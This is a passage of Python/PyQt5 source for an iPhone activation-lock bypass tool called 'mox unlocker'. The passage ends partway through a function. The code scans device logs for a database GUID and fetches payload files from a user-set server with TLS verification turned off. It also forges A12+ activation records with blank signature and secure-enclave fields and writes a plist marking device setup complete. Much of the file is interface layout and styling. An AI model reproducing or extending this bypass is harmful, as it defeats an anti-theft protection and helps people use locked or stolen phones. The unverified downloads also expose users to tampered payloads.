# -*- coding: utf-8 -*-
"""
mox unlocker — green rebuild of the R1nderPest-style A12+ activation flow.

Pipeline: ideviceinfo detect -> syslog collect -> tracev3 GUID scan ->
server payload request -> sqlite validate -> AFC deploy -> plist dance -> reboot.
All tool paths, endpoints and timeouts live in config.json (hot-reloaded per stage).
"""

import asyncio
import base64
import ctypes
import json
import os
import plistlib
import re
import shutil
import ssl
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time
import urllib.request
from collections import Counter
from pathlib import Path
from typing import Optional, Tuple

from PyQt5 import QtCore, QtGui, QtWidgets

VERSION = 1.4

# --------------------------------------------------------------------------
# paths
# --------------------------------------------------------------------------

if getattr(sys, "frozen", False):
    RESOURCE_DIR = Path(getattr(sys, "_MEIPASS", Path(sys.executable).parent))
    APP_DIR = Path(sys.executable).parent
else:
    RESOURCE_DIR = Path(__file__).resolve().parent
    APP_DIR = RESOURCE_DIR

ASSETS = RESOURCE_DIR / "assets"
CONFIG_PATH = APP_DIR / "config.json"


def asset_pixmap(name: str, width: int, height: int) -> QtGui.QPixmap:
    """Load an asset without stretching it to the label's aspect ratio."""
    pixmap = QtGui.QPixmap(str(ASSETS / name))
    if pixmap.isNull():
        return pixmap
    return pixmap.scaled(
        width, height, QtCore.Qt.KeepAspectRatio, QtCore.Qt.SmoothTransformation
    )

CREATE_NO_WINDOW = 0x08000000 if sys.platform == "win32" else 0

DEFAULT_CONFIG = {
    "version": VERSION,
    "api_url": "// FILL: paste your payload server endpoint here, e.g. http://192.168.1.10:8001/get2.php — contract: GET ?prd=<ProductType>&guid=<GUID>&sn=<SerialNumber>&ver=<iOS> returns JSON success:true with links.step1_fixedfile, links.step2_bldatabase, links.step3_final",
    "update_check_url": "// FILL: optional endpoint returning JSON {version: <number>}; leave as-is to skip the update check",
    "tool_dir": "bin",
    "tools": {
        "ideviceinfo": "ideviceinfo.exe",
        "idevicediagnostics": "idevicediagnostics.exe",
        "pymobiledevice3": "pymobiledevice3.exe",
    },
    "timeouts": {
        "command": 15,
        "syslog_collect": 180,
        "reboot_wait": 300,
        "http": 30,
        "download": 120,
        "post_connect_delay": 12,
        "max_guid_attempts": 3,
        "signal_dfu": 90,
        "signal_recovery": 60,
        "signal_normal": 120,
    },
}


def load_config() -> dict:
    """Read config.json fresh on every call — hot-reload, no restart needed."""
    cfg = json.loads(json.dumps(DEFAULT_CONFIG))
    try:
        user = json.loads(CONFIG_PATH.read_text(encoding="utf-8"))
    except FileNotFoundError:
        try:
            CONFIG_PATH.write_text(json.dumps(DEFAULT_CONFIG, indent=2), encoding="utf-8")
        except OSError:
            pass
        return cfg
    except json.JSONDecodeError:
        return cfg
    if not isinstance(user, dict):
        return cfg
    for key, value in user.items():
        if isinstance(value, dict) and isinstance(cfg.get(key), dict):
            cfg[key].update(value)
        else:
            cfg[key] = value
    return cfg


def is_fill(value) -> bool:
    return not value or str(value).lstrip().startswith("// FILL")


def resolve_tool(cfg: dict, key: str) -> Optional[str]:
    name = cfg.get("tools", {}).get(key, "")
    if not name:
        return None
    direct = Path(name)
    if direct.is_absolute() and direct.is_file():
        return str(direct)
    tool_dir = APP_DIR / cfg.get("tool_dir", "bin")
    for candidate in (tool_dir / name, APP_DIR / name):
        if candidate.is_file():
            return str(candidate)
    return shutil.which(name)


def run_cmd(cfg: dict, cmd, timeout: Optional[int] = None) -> Tuple[int, str, str]:
    try:
        env = os.environ.copy()
        bin_dir = str(APP_DIR / cfg.get("tool_dir", "bin"))
        env["PATH"] = bin_dir + os.pathsep + env["PATH"]
        kwargs = {}
        if sys.platform == "win32":
            kwargs["creationflags"] = CREATE_NO_WINDOW
        result = subprocess.run(
            cmd,
            capture_output=True,
            text=True,
            timeout=timeout or cfg["timeouts"]["command"],
            env=env,
            **kwargs,
        )
        return result.returncode, result.stdout.strip(), result.stderr.strip()
    except subprocess.TimeoutExpired:
        return 124, "", "Command timed out"
    except Exception as exc:
        return 1, "", str(exc)


# --------------------------------------------------------------------------
# http
# --------------------------------------------------------------------------

_SSL_CTX = ssl._create_unverified_context()


def http_get(cfg: dict, url: str, timeout: Optional[int] = None) -> bytes:
    request = urllib.request.Request(url, headers={"User-Agent": "mox-unlocker"})
    with urllib.request.urlopen(
        request, timeout=timeout or cfg["timeouts"]["http"], context=_SSL_CTX
    ) as response:
        return response.read()


def http_download(cfg: dict, url: str, path: Path) -> bool:
    try:
        request = urllib.request.Request(url, headers={"User-Agent": "mox-unlocker"})
        with urllib.request.urlopen(
            request, timeout=cfg["timeouts"]["download"], context=_SSL_CTX
        ) as response, open(path, "wb") as handle:
            shutil.copyfileobj(response, handle, length=1024 * 1024)
        return path.is_file() and path.stat().st_size > 0
    except Exception:
        try:
            path.unlink(missing_ok=True)
        except OSError:
            pass
        return False


# --------------------------------------------------------------------------
# GUID extraction (tracev3 scan + RFC4122 confidence scoring)
# --------------------------------------------------------------------------

UUID_RE = re.compile(
    r"^[0-9A-F]{8}-[0-9A-F]{4}-[0-9A-F]{4}-[0-9A-F]{4}-[0-9A-F]{12}$", re.IGNORECASE
)
GUID_BYTES_RE = re.compile(
    rb"([0-9A-Fa-f]{8}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{12})"
)
BLDB_PATTERNS_UPPER = [b"BLDATABASEMANAGER.SQLITE", b"BLDATABASEMANAGER", b"BLDATABASE"]
DB_SIGNATURES = [
    b"BLDatabaseManager",
    b"BLDatabase",
    b"BLDatabaseManager.sqlite",
    b"bookassetd [Database]: Store is at file:///private/var/containers/Shared/SystemGroup",
]


def parse_tracev3_structure(data: bytes):
    signatures = []
    for pattern in DB_SIGNATURES:
        pos = 0
        while True:
            pos = data.find(pattern, pos)
            if pos == -1:
                break
            signatures.append(("string", pattern, pos))
            pos += len(pattern)
    return signatures


def validate_guid_structure(guid: str) -> bool:
    try:
        parts = guid.split("-")
        if len(parts) != 5:
            return False
        if len(parts[0]) != 8 or len(parts[1]) != 4 or len(parts[2]) != 4 or len(parts[3]) != 4 or len(parts[4]) != 12:
            return False
        if not all(c in "0123456789ABCDEF" for c in guid.replace("-", "")):
            return False
        if parts[2][0] != "4":
            return False
        if parts[3][0] not in "89AB":
            return False
        return True
    except Exception:
        return False


def get_context_string(data: bytes, start: int, end: int, context_size: int = 50) -> str:
    context_start = max(0, start - context_size)
    context_end = min(len(data), end + context_size)
    return data[context_start:context_end].decode("utf-8", errors="replace")


def extract_guid_candidates(data: bytes, context_pos: int, window_size: int = 512):
    candidates = []
    start = max(0, context_pos - window_size)
    end = min(len(data), context_pos + window_size)
    context_data = data[start:end]
    for match in GUID_BYTES_RE.finditer(context_data):
        guid = match.group(1).decode("ascii").upper()
        relative_pos = match.start() + start - context_pos
        if validate_guid_structure(guid):
            candidates.append(
                {
                    "guid": guid,
                    "position": relative_pos,
                    "context": get_context_string(context_data, match.start(), match.end()),
                }
            )
    return candidates


def analyze_guid_confidence(candidates):
    if not candidates:
        return None
    guid_counts = Counter(c["guid"] for c in candidates)
    scored = []
    for guid, count in guid_counts.items():
        score = count * 10
        positions = [c["position"] for c in candidates if c["guid"] == guid]
        close_positions = [p for p in positions if abs(p) < 100]
        if close_positions:
            score += len(close_positions) * 5
        before_positions = [p for p in positions if p < 0]
        if before_positions:
            score += len(before_positions) * 3
        scored.append((guid, score, count))
    scored.sort(key=lambda item: item[1], reverse=True)
    return scored


def scan_tracev3(path: Path) -> Optional[str]:
    try:
        data = path.read_bytes()
    except OSError:
        return None
    signatures = parse_tracev3_structure(data)
    all_candidates = []
    for _sig_type, pattern, pos in signatures:
        if pattern == b"BLDatabaseManager":
            all_candidates.extend(extract_guid_candidates(data, pos))
    if not all_candidates:
        return None
    scored = analyze_guid_confidence(all_candidates)
    if not scored:
        return None
    return scored[0][0]


# --------------------------------------------------------------------------
# Path B: offline session activation (signal stage) — protocol port
# --------------------------------------------------------------------------

SIGNAL_MIN_IOS = (12, 0)
SIGNAL_MAX_IOS = (26, 1)

PURPLEBUDDY_XML = (
    '<?xml version="1.0" encoding="UTF-8"?>\n'
    '<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" '
    '"http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n'
    '<plist version="1.0">\n'
    "<dict>\n"
    "  <key>SetupDone</key><true/>\n"
    "  <key>SetupFinishedAllSteps</key><true/>\n"
    "  <key>SetupVersion</key><integer>1</integer>\n"
    "</dict>\n"
    "</plist>\n"
)


def parse_ios_version(text: str) -> Optional[Tuple[int, ...]]:
    try:
        parts = tuple(int(p) for p in str(text).split(".")[:3])
    except ValueError:
        return None
    return parts or None


def is_signal_supported(version_text: str) -> bool:
    """iOS 12-26.1: offline session path exists. <12: no drmHandshake session. 26.2+: removed by Apple."""
    ver = parse_ios_version(version_text)
    if ver is None:
        return False
    padded = ver + (0,) * (3 - len(ver))
    return SIGNAL_MIN_IOS <= padded[:2] <= SIGNAL_MAX_IOS


def build_offline_handshake(session_info: dict, udid: str) -> dict:
    """Stage 2 replacement: echo HandshakeRequestMessage, empty SEP-side blobs."""
    hrm = session_info.get("HandshakeRequestMessage", b"")
    return {
        "FDRBlob": b"",
        "SUInfo": {},
        "HandshakeResponseMessage": hrm if hrm else b"",
        "serverKP": b"",
        "UniqueDeviceID": udid or "",
    }


def build_account_token_xml(imei, meid, serial, udid, product_type) -> bytes:
    template = (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" '
        '"http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n'
        '<plist version="1.0">\n'
        "<dict>\n"
        "  <key>InStoreActivation</key>\n"
        "  <false/>\n"
        "  <key>IMEI</key>\n"
        "  <string>%s</string>\n"
        "  <key>MEID</key>\n"
        "  <string>%s</string>\n"
        "  <key>SerialNumber</key>\n"
        "  <string>%s</string>\n"
        "  <key>UniqueDeviceID</key>\n"
        "  <string>%s</string>\n"
        "  <key>ProductType</key>\n"
        "  <string>%s</string>\n"
        "</dict>\n"
        "</plist>"
    )
    return (
        template
        % (
            imei or "",
            meid or "",
            serial or "",
            udid or "",
            product_type or "",
        )
    ).encode("utf-8")


def cert_blob_from_value(value) -> bytes:
    """lockdownd returns data | base64 string | array — mirror cert_extract.c."""
    if isinstance(value, (bytes, bytearray)):
        return bytes(value)
    if isinstance(value, str):
        try:
            return base64.b64decode(value)
        except Exception:
            return b""
    if isinstance(value, (list, tuple)) and value:
        return cert_blob_from_value(value[0])
    return b""


def build_a12_record(dev: dict, certs: dict, ecid, chip_id, hardware_model) -> dict:
    """A12+ activation record; SEP-sealed fields stay empty by design."""
    return {
        "AccountToken": build_account_token_xml(
            dev.get("imei"),
            dev.get("meid"),
            dev.get("serial"),
            dev.get("udid"),
            dev.get("product_type"),
        ),
        "AccountTokenCertificate": certs.get("AccountTokenCertificate", b""),
        "AccountTokenSignature": b"",
        "DeviceCertificate": certs.get("DeviceCertificate", b""),
        "FairPlayKeyData": b"",
        "UniqueDeviceCertificate": certs.get("UniqueDeviceCertificate", b""),
        "ack-received": True,
        "unbrick": True,
        "ECID": str(ecid),
        "HardwareModel": hardware_model or "",
        "ChipID": int(chip_id),
        "RKCData": b"",
        "SepNonce": b"",
        "SessionMode": True,
    }


def _find_irecv(is_recovery: bool, deadline: float):
    """Poll usb until a device in DFU (or recovery) mode appears."""
    from pymobiledevice3.exceptions import IRecvNoDeviceConnectedError
    from pymobiledevice3.irecv import IRecv

    while time.time() < deadline:
        try:
            return IRecv(is_recovery=is_recovery, timeout=3.0)
        except IRecvNoDeviceConnectedError:
            time.sleep(2)
    return None


# --------------------------------------------------------------------------
# glow widgets
# --------------------------------------------------------------------------

class PixmapLabel(QtWidgets.QLabel):
    """Image-only label with a genuinely transparent background."""

    def __init__(self, parent=None):
        super().__init__(parent)
        self.setAutoFillBackground(False)
        self.setAttribute(QtCore.Qt.WA_TranslucentBackground)
        self.setAlignment(QtCore.Qt.AlignCenter)

    def paintEvent(self, _event):
        pixmap = self.pixmap()
        if pixmap is None or pixmap.isNull():
            return
        painter = QtGui.QPainter(self)
        painter.setRenderHint(QtGui.QPainter.SmoothPixmapTransform)
        x = (self.width() - pixmap.width()) // 2
        y = (self.height() - pixmap.height()) // 2
        painter.drawPixmap(x, y, pixmap)


class RadialGlow(QtWidgets.QWidget):
    def __init__(self, parent=None, color=QtGui.QColor("#6366f1"),
                 max_alpha: int = 60, fx: float = 0.5, fy: float = 0.5,
                 spread: float = 1.0):
        super().__init__(parent)
        self._color = color
        self._max_alpha = max_alpha
        self._fx = fx
        self._fy = fy
        self._spread = spread
        self.setAttribute(QtCore.Qt.WA_TransparentForMouseEvents)

    def paintEvent(self, _event):
        painter = QtGui.QPainter(self)
        painter.setRenderHint(QtGui.QPainter.Antialiasing)
        w, h = self.width(), self.height()
        radius = max(w, h) * 0.6 * self._spread
        gradient = QtGui.QRadialGradient(
            QtCore.QPointF(w * self._fx, h * self._fy), radius
        )
        c = self._color
        gradient.setColorAt(0.0, QtGui.QColor(c.red(), c.green(), c.blue(), self._max_alpha))
        gradient.setColorAt(0.55, QtGui.QColor(c.red(), c.green(), c.blue(), self._max_alpha // 3))
        gradient.setColorAt(1.0, QtGui.QColor(c.red(), c.green(), c.blue(), 0))
        painter.fillRect(self.rect(), gradient)


# --------------------------------------------------------------------------
# stylesheet
# --------------------------------------------------------------------------

STYLESHEET = """
QWidget {
    font-family: "Segoe UI", "Inter", "DejaVu Sans", sans-serif;
    color: #172033;
}
QMainWindow#root, QFrame#homeFrame, QFrame#introFrame { background-color: #f5f7fb; }
QLabel { color: #172033; background: transparent; }
QFrame#sideCard, QFrame#logCard, QFrame#chip, QFrame#statusCard {
    background-color: #ffffff;
    border: 1px solid #e2e8f0;
    border-radius: 18px;
}
QFrame#statusCard { border-color: #c7d2fe; }
QFrame#shimmerTrack { background-color: #e2e8f0; border-radius: 5px; }
QFrame#shimmerBar { background-color: #6366f1; border-radius: 5px; }
QFrame#pbFrame { background-color: #ffffff; border: 1px solid #e2e8f0; border-radius: 18px; }
QFrame#progressFrame {
    background-color: qlineargradient(x1:0, y1:0, x2:1, y2:0, stop:0 #4f46e5, stop:1 #06b6d4);
    border-radius: 18px;
}
QFrame#overlay { background-color: rgba(15, 23, 42, 70); }
QFrame#infoCard {
    background-color: #ffffff;
    border: 1px solid #c7d2fe;
    border-radius: 18px;
}
QLabel#brandLabel { color: #4f46e5; font-size: 18px; font-weight: 700; }
QLabel#cardTitle { color: #64748b; font-size: 11px; font-weight: 700; }
QLabel#infoTitle { color: #4f46e5; font-size: 15px; font-weight: 700; background: transparent; }
QLabel#infoBody { color: #475569; font-size: 11px; font-weight: 400; background: transparent; }
QLabel#loadingLabel { color: #334155; font-size: 13px; font-weight: 500; background: transparent; }
QLabel#pageTitle { color: #0f172a; font-size: 30px; font-weight: 700; }
QLabel#pageSub { font-size: 14px; font-weight: 400; color: #64748b; }
QLabel#chipLabel { font-size: 11px; font-weight: 600; color: #475569; background: transparent; }
QPushButton#activateButton {
    background-color: qlineargradient(x1:0, y1:0, x2:1, y2:0, stop:0 #4f46e5, stop:1 #7c3aed);
    color: #ffffff;
    border: none;
    border-radius: 14px;
    font-size: 14px;
    font-weight: 700;
}
QPushButton#activateButton:hover {
    background-color: qlineargradient(x1:0, y1:0, x2:1, y2:0, stop:0 #6366f1, stop:1 #8b5cf6);
}
QPushButton#activateButton:pressed {
    background-color: #4338ca;
}
QPushButton#activateButton:disabled { background-color: #e2e8f0; color: #94a3b8; }
QPushButton#activateButton[state="done"] {
    background-color: qlineargradient(x1:0, y1:0, x2:1, y2:0, stop:0 #0891b2, stop:1 #06b6d4);
    color: #ffffff;
}
QPushButton#activateButton[state="off"] { background-color: #e2e8f0; color: #94a3b8; }
QPushButton#pathBButton {
    background-color: qlineargradient(x1:0, y1:0, x2:1, y2:0, stop:0 #0891b2, stop:1 #06b6d4);
    color: #ffffff;
    border: none;
    border-radius: 14px;
    font-size: 14px;
    font-weight: 700;
}
QPushButton#pathBButton:hover {
    background-color: qlineargradient(x1:0, y1:0, x2:1, y2:0, stop:0 #0e7490, stop:1 #22d3ee);
}
QPushButton#pathBButton:pressed { background-color: #0e7490; }
QPushButton#pathBButton:disabled { background-color: #e2e8f0; color: #94a3b8; }
QPushButton#popupBtn {
    background-color: #4f46e5;
    color: #ffffff;
    border: none;
    border-radius: 10px;
    font-size: 11px;
    font-weight: 700;
}
QPushButton#popupBtn:hover { background-color: #6366f1; }
QListWidget#logList {
    background-color: transparent;
    color: #334155;
    border: none;
    outline: none;
    font-size: 11px;
    font-weight: 400;
}
QListWidget#logList::item { padding: 3px 5px; }
QListWidget#logList::item:selected {
    background-color: #e0e7ff;
    color: #312e81;
}
QScrollBar:vertical { background: #f1f5f9; width: 9px; margin: 0; }
QScrollBar::handle:vertical { background: #a5b4fc; border-radius: 4px; min-height: 30px; }
QScrollBar::add-line:vertical, QScrollBar::sub-line:vertical { height: 0; width: 0; }
QScrollBar::add-page:vertical, QScrollBar::sub-page:vertical { background: transparent; }
QToolTip {
    background-color: #ffffff;
    color: #4f46e5;
    border: 1px solid #c7d2fe;
    padding: 5px;
}
"""


# --------------------------------------------------------------------------
# main window
# --------------------------------------------------------------------------

class MoxMainWindow(QtWidgets.QMainWindow):
    sig_log = QtCore.pyqtSignal(str)
    sig_progress = QtCore.pyqtSignal(int)
    sig_intro_status = QtCore.pyqtSignal(str)
    sig_device = QtCore.pyqtSignal(dict)
    sig_device_info = QtCore.pyqtSignal(str)
    sig_home = QtCore.pyqtSignal()
    sig_info = QtCore.pyqtSignal(str, str, str)
    sig_loading = QtCore.pyqtSignal(str)
    sig_button = QtCore.pyqtSignal(str, str)
    sig_unlock_started = QtCore.pyqtSignal()
    sig_unlock_finished = QtCore.pyqtSignal(bool)

    def __init__(self, argv=None):
        super().__init__()
        self.cli_args = list(argv or [])
        self._stop = threading.Event()
        self._found = False
        self._unlock_running = False
        self._unlock_mode = "mixed"
        self._shimmer_x = 0
        self._shimmer_dir = 1
        self._prog_anim = None
        self.ios_ver = "26.1"
        self._build_ui()
        self._connect_signals()
        self._search_thread = threading.Thread(target=self._search_loop, daemon=True)
        self._search_thread.start()

    # ------------------------------------------------------------------ ui

    def _build_ui(self):
        self.setObjectName("root")
        self.setWindowTitle("mox unlocker")
        self.setWindowIcon(QtGui.QIcon(str(ASSETS / "icon.ico")))
        self.resize(1087, 630)
        self.setMinimumSize(QtCore.QSize(1087, 630))
        self.setMaximumSize(QtCore.QSize(1087, 630))

        central = QtWidgets.QWidget(self)
        central.setObjectName("central")
        central.setFixedSize(1087, 630)
        self.setCentralWidget(central)

        # ---- home page (added first = bottom of stack)
        home = QtWidgets.QFrame(central)
        home.setObjectName("homeFrame")
        home.setGeometry(QtCore.QRect(0, 0, 1087, 630))
        self.HomePage = home

        top_glow = RadialGlow(
            home, color=QtGui.QColor("#818cf8"), max_alpha=28, fx=0.5, fy=0.0, spread=1.2
        )
        top_glow.setGeometry(QtCore.QRect(400, 0, 687, 300))

        self.deviceName = QtWidgets.QLabel(home)
        self.deviceName.setGeometry(QtCore.QRect(40, 22, 701, 52))
        self.deviceName.setObjectName("pageTitle")
        self.deviceName.setText("Device Name")

        self.deviceInfo = QtWidgets.QLabel(home)
        self.deviceInfo.setGeometry(QtCore.QRect(40, 76, 701, 30))
        self.deviceInfo.setObjectName("pageSub")
        self.deviceInfo.setText("iOS Version: -, not checked")

        # side card with phone
        side = QtWidgets.QFrame(home)
        side.setObjectName("sideCard")
        side.setGeometry(QtCore.QRect(40, 130, 291, 481))
        phone = PixmapLabel(side)
        phone.setGeometry(QtCore.QRect(25, 20, 241, 441))
        phone.setPixmap(asset_pixmap("glow_phone.png", 241, 441))

        # log card
        log_card = QtWidgets.QFrame(home)
        log_card.setObjectName("logCard")
        log_card.setGeometry(QtCore.QRect(350, 130, 721, 351))
        log_title = QtWidgets.QLabel(log_card)
        log_title.setObjectName("cardTitle")
        log_title.setGeometry(QtCore.QRect(20, 12, 300, 24))
        log_title.setText("ACTIVITY")
        self.listWidget = QtWidgets.QListWidget(log_card)
        self.listWidget.setObjectName("logList")
        self.listWidget.setGeometry(QtCore.QRect(20, 45, 681, 286))
        self.listWidget.setWordWrap(True)

        # status chips
        self.activationState = self._make_chip(home, 350, 490, 171, 51,
                                               "Activation state: No", 12)
        self.deviceUDID = self._make_chip(home, 530, 490, 371, 51,
                                          "UDID: ", 11)
        self.iOSVersion = self._make_chip(home, 910, 490, 161, 51,
                                          "iOS Version: -", 11)

        # unlock buttons + progress overlay
        self.activateButton = QtWidgets.QPushButton(home)
        self.activateButton.setGeometry(QtCore.QRect(350, 560, 355, 51))
        self.activateButton.setObjectName("activateButton")
        self.activateButton.setCursor(QtGui.QCursor(QtCore.Qt.PointingHandCursor))
        self.activateButton.setText("UNLOCK MIXED")
        self.activateButton.setProperty("state", "")

        self.pathBButton = QtWidgets.QPushButton(home)
        self.pathBButton.setGeometry(QtCore.QRect(716, 560, 355, 51))
        self.pathBButton.setObjectName("pathBButton")
        self.pathBButton.setCursor(QtGui.QCursor(QtCore.Qt.PointingHandCursor))
        self.pathBButton.setText("PATH B")
        self.pathBButton.setProperty("state", "")

        self.pbFrame = QtWidgets.QFrame(home)
        self.pbFrame.setObjectName("pbFrame")
        self.pbFrame.setGeometry(QtCore.QRect(350, 560, 721, 51))
        self.progressFrame = QtWidgets.QFrame(self.pbFrame)
        self.progressFrame.setObjectName("progressFrame")
        self.progressFrame.setGeometry(QtCore.QRect(0, 0, 0, 51))
        self.pbFrame.hide()

        # ---- info popup overlay
        info_overlay = QtWidgets.QFrame(central)
        info_overlay.setObjectName("overlay")
        info_overlay.setGeometry(QtCore.QRect(0, 0, 1087, 630))
        self.InfoNotification = info_overlay
        info_card = QtWidgets.QFrame(info_overlay)
        info_card.setObjectName("infoCard")
        info_card.setGeometry(QtCore.QRect(770, 40, 301, 161))
        self.messageTitle = QtWidgets.QLabel(info_card)
        self.messageTitle.setObjectName("infoTitle")
        self.messageTitle.setGeometry(QtCore.QRect(14, 12, 273, 30))
        self.messageTitle.setText("Message Title")
        self.messageContent = QtWidgets.QLabel(info_card)
        self.messageContent.setObjectName("infoBody")
        self.messageContent.setGeometry(QtCore.QRect(14, 44, 273, 74))
        self.messageContent.setWordWrap(True)
        self.messageContent.setAlignment(
            QtCore.Qt.AlignLeading | QtCore.Qt.AlignLeft | QtCore.Qt.AlignTop
        )
        self.messageContent.setText("Message content")
        self.closePopup = QtWidgets.QPushButton(info_card)
        self.closePopup.setObjectName("popupBtn")
        self.closePopup.setGeometry(QtCore.QRect(156, 116, 131, 31))
        self.closePopup.setCursor(QtGui.QCursor(QtCore.Qt.PointingHandCursor))
        self.closePopup.setText("Close")

        # ---- loading popup overlay
        load_overlay = QtWidgets.QFrame(central)
        load_overlay.setObjectName("overlay")
        load_overlay.setGeometry(QtCore.QRect(0, 0, 1087, 630))
        self.LoadingNotification = load_overlay
        load_card = QtWidgets.QFrame(load_overlay)
        load_card.setObjectName("infoCard")
        load_card.setGeometry(QtCore.QRect(770, 40, 301, 71))
        self.loadingText = QtWidgets.QLabel(load_card)
        self.loadingText.setObjectName("loadingLabel")
        self.loadingText.setGeometry(QtCore.QRect(14, 10, 273, 51))
        self.loadingText.setWordWrap(True)
        self.loadingText.setText("Connecting to server...")

        # ---- intro screen (top of stack)
        intro = QtWidgets.QFrame(central)
        intro.setObjectName("introFrame")
        intro.setGeometry(QtCore.QRect(0, 0, 1087, 630))
        self.Intro = intro

        intro_glow = RadialGlow(
            intro, color=QtGui.QColor("#c7d2fe"), max_alpha=42, fx=0.2, fy=0.2, spread=1.1
        )
        intro_glow.setGeometry(QtCore.QRect(-120, -80, 650, 520))
        bottom_glow = RadialGlow(
            intro, color=QtGui.QColor("#67e8f9"), max_alpha=38, fx=0.8, fy=0.95, spread=1.3
        )
        bottom_glow.setGeometry(QtCore.QRect(500, 300, 587, 330))

        phone_intro = PixmapLabel(intro)
        phone_intro.setGeometry(QtCore.QRect(565, 20, 470, 590))
        phone_intro.setPixmap(asset_pixmap("glow_phone.png", 470, 590))

        logo = PixmapLabel(intro)
        logo.setGeometry(QtCore.QRect(80, 58, 72, 72))
        logo.setPixmap(asset_pixmap("logo.png", 72, 72))

        brand_label = QtWidgets.QLabel(intro)
        brand_label.setObjectName("brandLabel")
        brand_label.setGeometry(QtCore.QRect(166, 76, 300, 36))
        brand_label.setText("mox unlocker")

        self.welcomeTitle = QtWidgets.QLabel(intro)
        self.welcomeTitle.setGeometry(QtCore.QRect(80, 165, 500, 90))
        self.welcomeTitle.setObjectName("pageTitle")
        self.welcomeTitle.setText("Welcome to mox unlocker")

        self.welcomeMessage = QtWidgets.QLabel(intro)
        self.welcomeMessage.setGeometry(QtCore.QRect(80, 265, 480, 90))
        self.welcomeMessage.setWordWrap(True)
        self.welcomeMessage.setStyleSheet(
            "font-size: 16px; font-weight: 400; color: #475569; background: transparent;"
        )
        self.welcomeMessage.setText(
            "iCloud activation for iPhone X – 17 Pro Max. "
            "Connect your device to get started."
        )

        status_card = QtWidgets.QFrame(intro)
        status_card.setObjectName("statusCard")
        status_card.setGeometry(QtCore.QRect(80, 390, 470, 142))

        self.introStatusLabel = QtWidgets.QLabel(status_card)
        self.introStatusLabel.setGeometry(QtCore.QRect(24, 18, 422, 28))
        self.introStatusLabel.setAlignment(QtCore.Qt.AlignLeft | QtCore.Qt.AlignVCenter)
        self.introStatusLabel.setStyleSheet(
            "font-size: 16px; font-weight: 700; color: #4f46e5; background: transparent;"
        )
        self.introStatusLabel.setText("Searching for devices...")

        self.introHintLabel = QtWidgets.QLabel(status_card)
        self.introHintLabel.setGeometry(QtCore.QRect(24, 52, 422, 42))
        self.introHintLabel.setWordWrap(True)
        self.introHintLabel.setStyleSheet(
            "font-size: 12px; font-weight: 400; color: #64748b; background: transparent;"
        )
        self.introHintLabel.setText("Connect your iPhone via USB to begin.")

        shimmer_track = QtWidgets.QFrame(status_card)
        shimmer_track.setObjectName("shimmerTrack")
        shimmer_track.setGeometry(QtCore.QRect(24, 115, 422, 10))
        self.pb1 = QtWidgets.QFrame(shimmer_track)
        self.pb1.setObjectName("shimmerBar")
        self.pb1.setGeometry(QtCore.QRect(0, 0, 72, 10))

        self.InfoNotification.hide()
        self.LoadingNotification.hide()

        # stack order: home < info < loading < intro
        self.Intro.raise_()
        self.LoadingNotification.raise_()
        self.InfoNotification.raise_()
        self.Intro.raise_()

    def _make_chip(self, parent, x, y, w, h, text, font_size):
        frame = QtWidgets.QFrame(parent)
        frame.setObjectName("chip")
        frame.setGeometry(QtCore.QRect(x, y, w, h))
        label = QtWidgets.QLabel(frame)
        label.setObjectName("chipLabel")
        label.setGeometry(QtCore.QRect(12, 0, w - 24, h))
        label.setAlignment(QtCore.Qt.AlignLeft | QtCore.Qt.AlignVCenter)
        label.setStyleSheet(f"font-size: {font_size}px;")
        label.setText(text)
        frame._label = label
        return label

    # ------------------------------------------------------------- signals

    def _connect_signals(self):
        self.sig_log.connect(self._on_log)
        self.sig_progress.connect(self._on_progress)
        self.sig_intro_status.connect(self._on_intro_status)
        self.sig_device.connect(self._on_device)
        self.sig_device_info.connect(self.deviceInfo.setText)
        self.sig_home.connect(self._on_home)
        self.sig_info.connect(self._on_info)
        self.sig_loading.connect(self._on_loading)
        self.sig_button.connect(self._on_button)
        self.sig_unlock_started.connect(self._on_unlock_started)
        self.sig_unlock_finished.connect(self._on_unlock_finished)
        self.activateButton.clicked.connect(lambda: self.start_unlock("mixed"))
        self.pathBButton.clicked.connect(lambda: self.start_unlock("pathb"))
        self.closePopup.clicked.connect(self.InfoNotification.hide)

        self._shimmer_timer = QtCore.QTimer(self)
        self._shimmer_timer.setInterval(30)
        self._shimmer_timer.timeout.connect(self._shimmer_tick)
        self._shimmer_timer.start()

    def log(self, message: str):
        self.sig_log.emit(message)

    @QtCore.pyqtSlot(str)
    def _on_log(self, message: str):
        self.listWidget.addItem(message)
        self.listWidget.scrollToBottom()

    @QtCore.pyqtSlot(str)
    def _on_intro_status(self, text: str):
        self.introStatusLabel.setText(text)
        if text == "Toolchain missing":
            self.introHintLabel.setText(
                "Add ideviceinfo.exe to bin/ or set tools.ideviceinfo in config.json."
            )
        elif text == "Searching for devices...":
            self.introHintLabel.setText("Connect your iPhone via USB to begin.")
        elif text == "Device connected!":
            self.introHintLabel.setText("Device detected. Checking compatibility...")
        else:
            self.introHintLabel.setText("Keep the device connected while we check for updates.")

    @QtCore.pyqtSlot(int)
    def _on_progress(self, value: int):
        target = max(0, min(721, round(value * 7.21)))
        if self._prog_anim is not None:
            self._prog_anim.stop()
        anim = QtCore.QVariantAnimation(self)
        anim.setStartValue(self.progressFrame.width())
        anim.setEndValue(target)
        anim.setDuration(300)
        anim.setEasingCurve(QtCore.QEasingCurve.OutCubic)
        anim.valueChanged.connect(
            lambda v, frame=self.progressFrame: frame.setFixedWidth(int(v))
        )
        self._prog_anim = anim
        anim.start()

    @QtCore.pyqtSlot(dict)
    def _on_device(self, info: dict):
        self.deviceName.setText(info.get("DeviceName", "Device"))
        self.deviceUDID.setText(f"UDID: {info.get('UniqueDeviceID', '')}")
        version = info.get("ProductVersion", "-")
        self.ios_ver = version
        self.iOSVersion.setText(f"iOS Version: {version}")
        self.deviceInfo.setText(f"iOS Version: {version}")
        if info.get("ActivationState") == "Activated":
            self.activationState.setText("Activation state: Yes")
            self.sig_button.emit("Unlocked", "done")
            self.log("[*] Your device is already activated!")
        else:
            self.activationState.setText("Activation state: No")
        self.log("[*] Device connected!")
        sim = info.get("kSIMStatus") or info.get("SIMStatus") or ""
